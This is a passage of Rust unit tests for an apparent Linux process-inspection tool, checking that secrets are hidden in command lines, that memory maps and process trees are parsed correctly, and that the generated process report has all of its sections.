        let args = ["gpg", "-c", "sleep 30; :", "--passphrase", "correct horse battery staple"];
        use std::os::unix::process::CommandExt;
        let mut c = std::process::Command::new("/bin/sh").arg0(args[0]).args(&args[1..]).spawn().unwrap();
        std::thread::sleep(std::time::Duration::from_millis(200));
        let line = crate::sys::proc::command_line(c.id());
        let told = [shown_command(c.id() as i32, &line), shown_command(i32::MAX, "app --token abc")];
        let _ = c.kill();
        let _ = c.wait();
        assert_eq!(told, ["gpg -c sleep 30; : --passphrase (left out)", "app --token (left out)"], "{line}");
    }

    /// Paths with spaces, deleted files, and anonymous executable regions.
    #[test]
    fn memory_map() {
        let t = "\
55d0c000-55d0e000 r--p 00000000 08:01 131  /usr/bin/cat
55d0e000-55d12000 r-xp 00002000 08:01 131  /usr/bin/cat
7f00-7f01 rwxp 00000000 00:00 0
7f01-7f02 r-xp 00000000 00:05 9    /memfd:x (deleted)
7f02-7f03 r--p 00000000 08:01 77   /opt/my app/lib.so
7ffd-7ffe rw-p 00000000 00:00 0    [stack]
";
        let (files, n) = maps(t);
        assert_eq!(n, MapCounts { anon_exec: 1, write_exec: 1 });
        assert_eq!(files["/usr/bin/cat"].regions, 2);
        assert_eq!(files["/usr/bin/cat"].perms.iter().cloned().collect::<Vec<_>>(), vec!["r--p", "r-xp"]);
        assert!(files.contains_key("/memfd:x (deleted)") && files.contains_key("/opt/my app/lib.so") && files.contains_key("[stack]"));
    }

    /// Children depth first, each under its parent.
    #[test]
    fn tree_order() {
        let p = |pid, ppid| Sample { pid, ppid, comm: format!("p{pid}"), cmd: String::new(), uid: 0, state: 'S', threads: 1, rss: 0, ticks: 0, start: 0, kernel: false, io: None, fds: None };
        let all = [p(1, 0), p(10, 1), p(11, 10), p(12, 1), p(13, 11)];
        let mut by_parent: HashMap<i32, Vec<&Sample>> = HashMap::new();
        for x in &all {
            by_parent.entry(x.ppid).or_default().push(x);
        }
        let d: Vec<(usize, i32)> = descendants(1, &by_parent, 100).into_iter().map(|(d, s)| (d, s.pid)).collect();
        assert_eq!(d, vec![(1, 10), (2, 11), (3, 13), (1, 12)]);
        assert_eq!(descendants(1, &by_parent, 2).len(), 2);
        assert_eq!(file_part(7, "kworker/0:1"), "process-7-kworker01");
    }

    /// This test's own process: every section is there, and nothing breaks a code block.
    #[test]
    fn own_process() {
        let d = crate::distro::detect();
        let pid = std::process::id() as i32;
        let md = build(&d, pid, None).expect("own process");
        for h in ["## The process", "## Signs", "## The executable", "## Started by", "## Network", "## Privileges and isolation", "## Open files", "## Memory map", "## Environment", "## Raw /proc files"] {
            assert!(md.contains(h), "missing {h}");
        }
        assert!(md.contains("SHA-256") && !md.contains("SHA-256 | can't read"));
        assert_eq!(md.matches("```").count() % 2, 0, "every code block closed");
        assert!(build(&d, pid, Some(u64::MAX)).is_err(), "a different start time is another process");
        assert!(build(&d, i32::MAX, None).is_err());
    }

    /// An environment area a program wrote its title over: leftovers aren't variables, and are
    /// counted rather than listed; rpm -V flags in words.
    #[test]
    fn overwritten_environment() {
        let raw = b"hd -D [listener] 0 of 10-100 startups\0\x002\0LANG=C.UTF-8\0";
        let (env, bad) = environment(raw);
        assert_eq!(bad, 2);
        assert_eq!(env, vec![("LANG".to_string(), Some("C.UTF-8".to_string()))]);
        assert_eq!(rpm_flags("S.5....T."), vec!["size", "digest", "modification time"]);
        assert_eq!(kib("11804 kB"), crate::util::fmt_bytes(11804 * 1024));
    }
}
